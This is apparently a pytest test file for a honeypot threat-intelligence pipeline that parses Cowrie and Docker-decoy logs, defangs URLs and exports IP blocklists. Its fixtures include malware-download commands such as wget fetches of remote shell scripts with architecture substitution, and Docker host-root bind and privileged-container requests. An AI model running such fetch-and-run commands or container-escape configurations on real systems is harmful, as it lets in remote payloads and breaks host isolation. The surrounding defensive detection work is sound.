import json

from conftest import TARGET, emit
from scripts.common import NY_SSH, defang, empty_state
from scripts.export_feeds import export
from scripts.extract_iocs import extract


def test_incomplete_transfers_keep_url_but_do_not_publish_hash(tmp_path):
    base = {"timestamp": f"{TARGET}T01:00:00Z", "src_ip": "45.142.212.21", "session": "test"}
    emit(tmp_path, NY_SSH, TARGET, [
        {**base, "eventid": "cowrie.session.file_upload", "partial": True, "shasum": "a" * 64},
        {**base, "eventid": "cowrie.session.file_download", "truncated": True,
         "shasum": "b" * 64, "url": "https://45.142.212.22/truncated"},
        {**base, "eventid": "cowrie.session.file_upload", "capture_complete": False, "shasum": "c" * 64},
        {**base, "eventid": "cowrie.session.file_upload", "capture_complete": True, "shasum": "d" * 64},
    ])
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert set(state["hashes"]) == {"d" * 64}
    assert state["ips"][base["src_ip"]]["sample_hashes"] == ["d" * 64]
    delivery = state["days"][str(TARGET)]["payload_delivery"]
    assert len(delivery) == 1
    assert next(iter(delivery.values()))["outcomes"] == ["attempted"]
    assert next(iter(delivery.values()))["sha256"] == []


def test_classification(sample, tmp_path):
    _, state = sample
    export(state, TARGET, tmp_path)
    blocklist = (tmp_path / "high-confidence-ips-24h.txt").read_text().splitlines()
    assert sorted(line for line in blocklist if not line.startswith("#")) == [
        "194.180.49.82", "2606:4700::1111", "45.142.212.21"]
    for feed, technique in (("gpu-miner-iocs", "T1082"), ("ollama-abusers-7d", "T1595"),
                            ("docker-escapes-7d", "T1611"), ("hassh-7d", "T1110")):
        payload = json.loads((tmp_path / f"{feed}.json").read_text())
        assert payload["count"] == 1
        assert technique in payload["items"][0]["mitre"]
    assert set(state["hashes"]) == {"a" * 64, "b" * 64}
    assert state["hashes"]["a" * 64]["defanged_urls"] == ["hxxp://194.180.49[.]82/path.sh"]


def test_defang():
    assert defang("HTTP://194.180.49.82/x.sh") == "hxxp://194.180.49[.]82/x.sh"
    assert defang("https://example.com:8443/a.b?x=c.d") == "hxxps://example[.]com:8443/a.b?x=c.d"
    assert defang("ftp://user:pass@example.com/a") == "fxp://example[.]com/a"


def test_auth_requires_prior_login_in_same_session(tmp_path):
    rows = []
    for address, events in {
        "45.142.212.19": [("login.success", "a"), ("command.input", "a")],
        "45.142.212.20": [("command.input", "b"), ("login.success", "b")],
        "45.142.212.21": [("login.success", "c"), ("command.input", "d")],
        "45.142.212.22": [("login.success", "e"), ("command.hybrid", "e")],
    }.items():
        for index, (eventid, session) in enumerate(events):
            rows.append(dict(src_ip=address, eventid=f"cowrie.{eventid}", session=session,
                             timestamp=f"{TARGET}T00:00:0{index}Z", provenance="llm_simulated"))
    emit(tmp_path, "cowrie-hybrid", TARGET, rows)
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert [ip for ip, row in state["ips"].items() if row["high_confidence"]] == ["45.142.212.19"]


def test_native_docker_deployment_fields_and_validation_flag(tmp_path):
    emit(tmp_path, "docker-decoy", TARGET, [
        {"timestamp": f"{TARGET}T01:00:00Z", "src_ip": "45.142.212.20",
         "deployment": {"Binds": ["/:/host:rw"]}},
        {"timestamp": f"{TARGET}T01:01:00Z", "src_ip": "45.142.212.21",
         "deployment": {"Privileged": True}},
        {"timestamp": f"{TARGET}T01:02:00Z", "src_ip": "45.142.212.22",
         "method": "POST", "path": "/v1.41/containers/create", "validation": True},
    ])
    state = empty_state()
    extract(TARGET, tmp_path, state)
    assert set(state["ips"]) == {"45.142.212.20", "45.142.212.21"}
    assert all(row["high_confidence"] for row in state["ips"].values())


def test_payload_delivery_outcomes_hygiene_and_sessions(tmp_path):
    from datetime import timedelta

    from scripts.extract_iocs import window_rows

    def event(day, session, eventid, **fields):
        return dict(src_ip="45.142.212.19", timestamp=f"{day}T01:00:00Z",
                    session=session, eventid=f"cowrie.{eventid}", **fields)

    first = TARGET - timedelta(days=1)
    emit(tmp_path, "cowrie-hybrid", first, [
        event(first, "a", "command.input",
              input="wget https://user:pass@EXAMPLE.NET:443/tool.sh?token=secret#fragment"),
        event(first, "a", "session.file_download.failed", url="https://example.net/tool.sh"),
        event(first, "validation", "command.input", input="wget https://example.net/validation"),
        event(first, "validation", "command.input", input="touch DASHBOARD_VALIDATION_test.bin"),
        event(first, "a", "command.hybrid", provenance="llm_simulated", input="wget https://example.net/simulated"),
        event(first, "a", "command.input", input="echo wget https://example.net/echoed"),
    ])
    emit(tmp_path, "cowrie-hybrid", TARGET, [
        event(TARGET, "a", "session.file_download", url="https://example.net/tool.sh", shasum="e" * 64),
        event(TARGET, "b", "command.input", input="curl https://example.net/tool.sh"),
        event(TARGET, "b", "session.file_download", url="https://example.net/part.sh", shasum="f" * 64,
              truncated=True),
        event(TARGET, "b", "command.input", input="curl http://127.0.0.1/local"),
    ])
    state = empty_state()
    extract(first, tmp_path, state)
    extract(TARGET, tmp_path, state)
    export(state, TARGET, tmp_path / "feeds")
    output = (tmp_path / "feeds/payload-delivery-7d.json").read_text()
    payload = json.loads(output)
    assert all(value not in output for value in ("secret", "pass", "fragment", "validation", "simulated", "echoed"))
    assert "sessions" not in output
    assert payload["count"] == 2
    by_url = {row["url_defanged"]: row for row in payload["items"]}
    item = by_url["hxxps://example[.]net/tool.sh"]
    assert item["outcomes"] == ["attempted", "captured"]
    assert item["session_count"] == 2
    assert item["sha256"] == ["e" * 64]
    assert by_url["hxxps://example[.]net/part.sh"]["sha256"] == []
    assert not window_rows(state, TARGET + timedelta(days=7), "payload_delivery", 7)


def test_shell_expansion_and_trailing_punctuation_in_urls():
    from scripts.common import urls

    assert urls(
        r"wget http://5.189.149.171/f/brute/m/.16_$(uname -m); "
        r"curl https://example.net/payload-${ARCH}; (wget https://example.org/file); "
        r"wget https://example.com/file],. && wget ftp://example.com/file\$ARCH"
    ) == {
        "hxxp://5.189.149[.]171/f/brute/m/.16_",
        "hxxps://example[.]net/payload-",
        "hxxps://example[.]org/file",
        "hxxps://example[.]com/file",
        "fxp://example[.]com/file",
    }
    assert urls("curl http://[2606:4700::1111]") == {"hxxp://[2606:4700::1111]"}
